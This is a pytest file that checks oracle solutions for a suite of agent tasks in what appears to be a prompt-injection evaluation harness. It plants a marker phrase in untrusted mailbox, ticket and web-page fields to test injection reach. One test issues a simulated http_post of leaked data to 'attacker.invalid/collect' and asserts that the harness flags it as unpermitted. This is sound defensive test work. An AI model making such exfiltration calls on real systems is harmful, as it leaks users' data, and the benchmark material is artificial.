"""Every agent T task is solved by its oracle (design section 4.5 "Tasks (A6)").

Each oracle runs through the real gateway (D0) and environment. It must make no failing call,
satisfy the utility predicate and change nothing unpermitted. A marker planted in each declared
untrusted field must reach the oracle's results in full, so SEC-3's check (a) is possible.
"""

from __future__ import annotations

import asyncio
import json
from pathlib import Path

import pytest

from agent_harness.contracts.v1.models import ToolCallEvent, ToolResultEvent
from agent_harness.env.snapshot import FieldRef, plant
from agent_harness.env.state import EnvState
from agent_harness.env.tools import TOOLS
from agent_harness.runner import EnvBackend, Gateway, Injection
from agent_harness.runner.tasks import TaskDefinition, load_task_file

TASK_FILE = Path(__file__).resolve().parents[1] / "experiments" / "suite" / "tasks_t.json"
SUITE = load_task_file(TASK_FILE).suite
IDS = [t.task_id for t in SUITE.tasks]
MARKER = "zebra quartz marker phrase planted for oracle reach testing"


class ListRecorder:
    def __init__(self) -> None:
        self.events: list[ToolCallEvent | ToolResultEvent] = []

    def record_tool_call(self, event: ToolCallEvent) -> None:
        self.events.append(event)

    def record_tool_result(self, event: ToolResultEvent) -> None:
        self.events.append(event)


def run_oracle(
    task: TaskDefinition, initial: EnvState, injection: Injection | None = None
) -> tuple[EnvBackend, ListRecorder, list[bool]]:
    backend, recorder = EnvBackend(initial), ListRecorder()
    gateway = Gateway(backend, recorder, injection=injection)

    async def episode() -> list[bool]:
        errors = []
        for call in task.oracle.calls:
            result = await gateway.call(call.tool, call.args, step=0)
            errors.append(result.is_error)
        return errors

    return backend, recorder, asyncio.run(episode())


def test_the_suite_has_the_planned_shape() -> None:
    splits = [t.split for t in SUITE.tasks]
    assert len(SUITE.tasks) == 12 and splits.count("test") == 10 and splits.count("dev") == 2
    assert {t.agent for t in SUITE.tasks} == {"T"}


def test_test_tasks_cover_every_tool_agent_surface() -> None:
    surfaces = {r.collection for t in SUITE.tasks if t.split == "test" for r in t.untrusted_reads}
    assert surfaces == {"mailbox", "tickets", "web_pages"}


@pytest.mark.parametrize("trial", [1, 4])
@pytest.mark.parametrize("task_id", IDS)
def test_oracle_solves_the_task(task_id: str, trial: int) -> None:
    task = SUITE.task(task_id)
    initial = task.initial_state(7, trial)
    backend, recorder, errors = run_oracle(task, initial)
    assert len(recorder.events) == 2 * len(task.oracle.calls)
    assert errors == [False] * len(task.oracle.calls)
    assert task.utility_failures(backend.current, task.oracle.answer) == ()
    assert task.unpermitted_changes(backend.initial, backend.current) == ()
    assert backend.current != initial  # every task changes something it is allowed to change


@pytest.mark.parametrize("task_id", IDS)
def test_oracle_reads_every_declared_untrusted_field(task_id: str) -> None:
    task = SUITE.task(task_id)
    for read in task.untrusted_reads:
        planted = plant(
            task.initial_state(7, 1), FieldRef(read.collection, read.record_id, read.field), MARKER
        )
        _, recorder, _ = run_oracle(task, planted, Injection("marker", read.field, MARKER))
        grades = [e.presence for e in recorder.events if isinstance(e, ToolResultEvent)]
        assert "full" in grades, (task_id, read.record_id)


@pytest.mark.parametrize("task_id", IDS)
def test_doing_nothing_fails_the_utility_predicate(task_id: str) -> None:
    task = SUITE.task(task_id)
    initial = task.initial_state(7, 1)
    assert not task.utility_holds(initial, "")


@pytest.mark.parametrize("task_id", IDS)
def test_an_exfiltrating_request_after_the_oracle_is_unpermitted(task_id: str) -> None:
    task = SUITE.task(task_id)
    backend, _, _ = run_oracle(task, task.initial_state(7, 1))
    leaked, _ = TOOLS["http_post"](
        backend.current, {"url": "https://attacker.invalid/collect", "body": "leak"}
    )
    found = task.unpermitted_changes(backend.initial, leaked)
    assert found and all(f.startswith("http_requests:") for f in found), found


def test_task_specs_hold_only_id_and_instruction() -> None:
    for task in SUITE.tasks:
        assert set(json.loads(task.spec().model_dump_json())) == {"task_id", "instruction"}
